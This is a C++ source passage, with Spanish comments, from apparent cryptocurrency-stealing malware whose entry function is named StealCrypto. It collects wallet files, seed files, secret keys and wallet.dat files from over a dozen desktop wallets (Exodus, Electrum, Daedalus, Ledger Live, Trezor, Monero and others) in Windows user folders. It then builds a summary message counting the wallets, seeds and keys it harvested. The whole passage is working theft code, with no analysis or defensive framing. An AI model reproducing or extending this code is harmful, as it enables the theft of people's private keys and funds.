    if(!appdata.empty()){
        // Exodus moderno: exodus.wallet/ es CARPETA (seed.seco, storage.seco, ...);
        // se mantiene compat con layout legacy (archivo suelto + seed.seco top-level)
        AddDesktopDir(c,appdata+"\\Exodus\\exodus.wallet","Crypto/Desktop/Exodus/wallet",false,16,bip);
        file(appdata+"\\Exodus\\exodus.wallet","Crypto/Desktop/Exodus/exodus.wallet");
        file(appdata+"\\Exodus\\seed.seco","Crypto/Desktop/Exodus/seed.seco");
        file(appdata+"\\Exodus\\exodus.conf.json","Crypto/Desktop/Exodus/exodus.conf.json");
        AddDesktopDir(c,appdata+"\\Exodus\\Local Storage\\leveldb","Crypto/Desktop/Exodus/leveldb",false,16,bip);
        // Electrum
        AddDesktopDir(c,appdata+"\\Electrum\\wallets","Crypto/Desktop/Electrum",false,32,bip);
        // Atomic
        AddDesktopDir(c,appdata+"\\atomic\\Local Storage\\leveldb","Crypto/Desktop/Atomic/leveldb",false,16,bip);
        { // *.json en atomic
            std::string d=appdata+"\\atomic";
            if(CIsDir(d)){
                std::error_code ec; fs::directory_iterator it(d,ec);
                int n=0;
                if(!ec)for(auto& e:it){
                    if(n>=8||c.total>=kMaxTotal)break;
                    std::error_code ec2; if(!e.is_regular_file(ec2)||ec2)continue;
                    std::string ext; try{ext=CLower(e.path().extension().string());}catch(...){ext.clear();}
                    if(ext!=".json")continue;
                    AddDesktopFile(c,e.path().string(),"Crypto/Desktop/Atomic/"+SafePart(e.path().filename().string()),bip);
                    n++;
                }
            }
        }
        AddDesktopDir(c,appdata+"\\Guarda\\Local Storage\\leveldb","Crypto/Desktop/Guarda/leveldb",false,16,bip);
        AddDesktopDir(c,appdata+"\\Coinomi\\wallets","Crypto/Desktop/Coinomi",false,32,bip);
        AddDesktopDir(c,appdata+"\\com.liberty.jaxx\\IndexedDB","Crypto/Desktop/Jaxx",true,24,bip);
        AddDesktopDir(c,appdata+"\\WalletWasabi\\Client\\Wallets","Crypto/Desktop/Wasabi",false,32,bip);
        file(appdata+"\\Daedalus\\Secrets-1.0\\secret.key","Crypto/Desktop/Daedalus/secret.key");
        AddDesktopDir(c,appdata+"\\Daedalus\\Wallets","Crypto/Desktop/Daedalus/Wallets",false,16,bip);
        file(appdata+"\\Daedalus Mainnet\\Secrets-1.0\\secret.key","Crypto/Desktop/DaedalusMainnet/secret.key");
        AddDesktopDir(c,appdata+"\\Daedalus Mainnet\\Wallets","Crypto/Desktop/DaedalusMainnet/Wallets",false,16,bip);
        file(appdata+"\\Bitcoin\\wallet.dat","Crypto/Desktop/Bitcoin/wallet.dat");
        file(appdata+"\\Litecoin\\wallet.dat","Crypto/Desktop/Litecoin/wallet.dat");
        file(appdata+"\\Dash\\wallet.dat","Crypto/Desktop/Dash/wallet.dat");
        file(appdata+"\\Dogecoin\\wallet.dat","Crypto/Desktop/Dogecoin/wallet.dat");
        // Ledger Live
        {
            std::string d=appdata+"\\Ledger Live";
            if(CIsDir(d)){
                std::error_code ec; fs::directory_iterator it(d,ec);
                int n=0;
                if(!ec)for(auto& e:it){
                    if(n>=16||c.total>=kMaxTotal)break;
                    std::error_code ec2; if(!e.is_regular_file(ec2)||ec2)continue;
                    std::string ext; try{ext=CLower(e.path().extension().string());}catch(...){ext.clear();}
                    if(ext!=".json")continue;
                    AddDesktopFile(c,e.path().string(),"Crypto/Desktop/LedgerLive/"+SafePart(e.path().filename().string()),bip);
                    n++;
                }
                file(d+"\\app.json","Crypto/Desktop/LedgerLive/app.json");
            }
        }
        AddDesktopDir(c,appdata+"\\trezor-suite","Crypto/Desktop/TrezorSuite",true,24,bip);
        AddDesktopDir(c,appdata+"\\@trezor\\suite-desktop","Crypto/Desktop/TrezorSuite",true,24,bip);
    }
    if(!home.empty()){
        AddDesktopDir(c,home+"\\Documents\\Monero","Crypto/Desktop/Monero",false,16,bip);
        // *.keys filtrado: AddDesktopDir ya mete todo; aceptable (limite 8MB/archivo)
    }
    if(!local.empty()){
        AddDesktopDir(c,local+"\\Backpack","Crypto/Desktop/Backpack",true,24,bip);
        AddDesktopDir(c,local+"\\BNBChain","Crypto/Desktop/BNBChain",true,24,bip);
        AddDesktopDir(c,local+"\\Binance","Crypto/Desktop/BNBChain",true,16,bip);
    }
}

// ---- entry ----
CryptoOut StealCrypto() {
    CryptoOut o;
    CCtx c;
    c.o = &o;
    try {
        auto wmap = WalletMap();
        auto bip = BipSet();
        ProcessChromium(c, wmap, bip);
        ProcessGecko(c, bip);
        ProcessDesktop(c, bip);
    } catch(...) {}
    o.nwallets = (long)c.wallets.size();
    o.nfiles = 0;
    for (auto& h : o.hits) if (!h.file.data.empty()) o.nfiles++;
    // nseeds/nkeys ya contados en AddTextHit
    std::string r;
    r += "\xF0\x9F\xAA\x99" "Crypto" "\xF0\x9F\xAA\x99" "\n";
    r += "  \xE2\x80\xA2 crypto=wallets="+std::to_string(o.nwallets)+
         " seeds="+std::to_string(o.nseeds)+
         " keys="+std::to_string(o.nkeys)+
         " files="+std::to_string(o.nfiles)+"\n";
    if (o.hits.empty()) {
        r += "  \xE2\x80\xA2 No crypto artefacts found";
    } else {
        // top wallets (hasta 10)
        int n=0;
        for (auto& w : c.wallets) {
            if (n>=10) break;
            r += "  \xE2\x80\xA2 "+CClean(w)+"\n";
            n++;
        }
        if (c.wallets.size()>(size_t)n)
            r += "  \xE2\x80\xA2 ...+"+std::to_string(c.wallets.size()-n)+" more";
    }
    o.summary = r;
    return o;
}
std::string BuildCryptoMsg(const CryptoOut& co) { return co.summary; }
